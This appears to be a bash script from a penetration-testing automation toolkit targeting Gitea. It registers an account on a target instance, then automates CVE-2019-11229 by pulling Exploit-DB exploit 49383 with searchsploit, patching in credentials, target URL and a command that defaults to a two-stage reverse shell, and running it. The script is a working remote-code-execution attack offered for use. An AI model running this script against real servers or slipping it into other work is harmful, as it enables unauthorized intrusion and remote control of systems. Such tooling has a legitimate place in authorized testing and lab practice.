#!/bin/bash
SCRIPTDIR=$(dirname "${BASH_SOURCE[0]}")

register_user_gitea() {
    if [[ -z $target_url ]]; then
        target_url="http://$ip:3000"
        echo "Target URL set to $target_url"
    fi
    if [[ -z $cookie_jar ]]; then
        cookie_jar=gitea_cookie.txt
    fi    
    if [[ -z $username ]]; then
        username="test"
    fi
    if [[ -z $password ]]; then
        password="password"
    fi
    if [[ -z $email ]]; then
        email="test@example.com"
    fi
    hidden_input=$(get_post_hidden_inputs "$target_url/user/sign_up")
    if [[ -z $hidden_input ]]; then
        echo "Failed to get hidden input from sign up page"
        return 1
    fi    
    curl -s  -b $cookie_jar -c $cookie_jar "$target_url/user/sign_up" $proxy_option \
        -d "user_name=$username" \
        -d "password=$password" \
        -d "retype=$password" \
        -d "email=$email" \
        -d $hidden_input
}

create_gitea_account() {
    register_user_gitea
}

#gitea

perform_cve_2019_11229() {
    local cve_dir="CVE-2019-11229"
    if [[ ! -d $cve_dir ]]; then
        mkdir $cve_dir
    fi
    if [[ -z $target_url ]]; then
        echo "target_url is not set"
        return 1
    fi
    if [[ -z $mirror_host ]]; then
        mirror_host=$(get_host_ip)
        echo "mirror_host is not set, using default $mirror_host"
    fi
    if [[ -z $mirror_port ]]; then
        mirror_port=3000
        echo "mirror_port is not set, using default $mirror_port"
    fi
    if [[ -z $username ]]; then
        echo "username is not set"
        return 1
    fi
    if [[ -z $password ]]; then
        echo "password is not set"
        return 1
    fi
    pushd $cve_dir || return 1
    if [[ ! -f 49383.py ]]; then
        searchsploit -m 49383
    fi
    if [[ -z $target_url ]]; then
        echo "target_url is not set"
        return 1
    fi
    if [[ -z $cmd ]]; then
        cmd=$(get_twostage_reverse_shell)
    fi
    cmd=$(escape_sed "$cmd")
    cp 49383.py temp.py
    sed -E -i "s/USERNAME = .*/USERNAME = \"$username\"/g" temp.py
    sed -E -i "s/PASSWORD = .*/PASSWORD = \"$password\"/g" temp.py
    sed -E -i "s/HOST_ADDR = .*/HOST_ADDR = \"$mirror_host\"/g" temp.py
    sed -E -i "s/PORT = .*/PORT = $mirror_port/g" temp.py
    sed -E -i "s/URL = .*/URL = '$(escape_sed "$target_url")'/g" temp.py
    sed -E -i "s/CMD = .*/CMD = '$cmd'/g" temp.py
    python3 temp.py | tee -a "$log_dir/49383.log"
    popd || exit 1
}
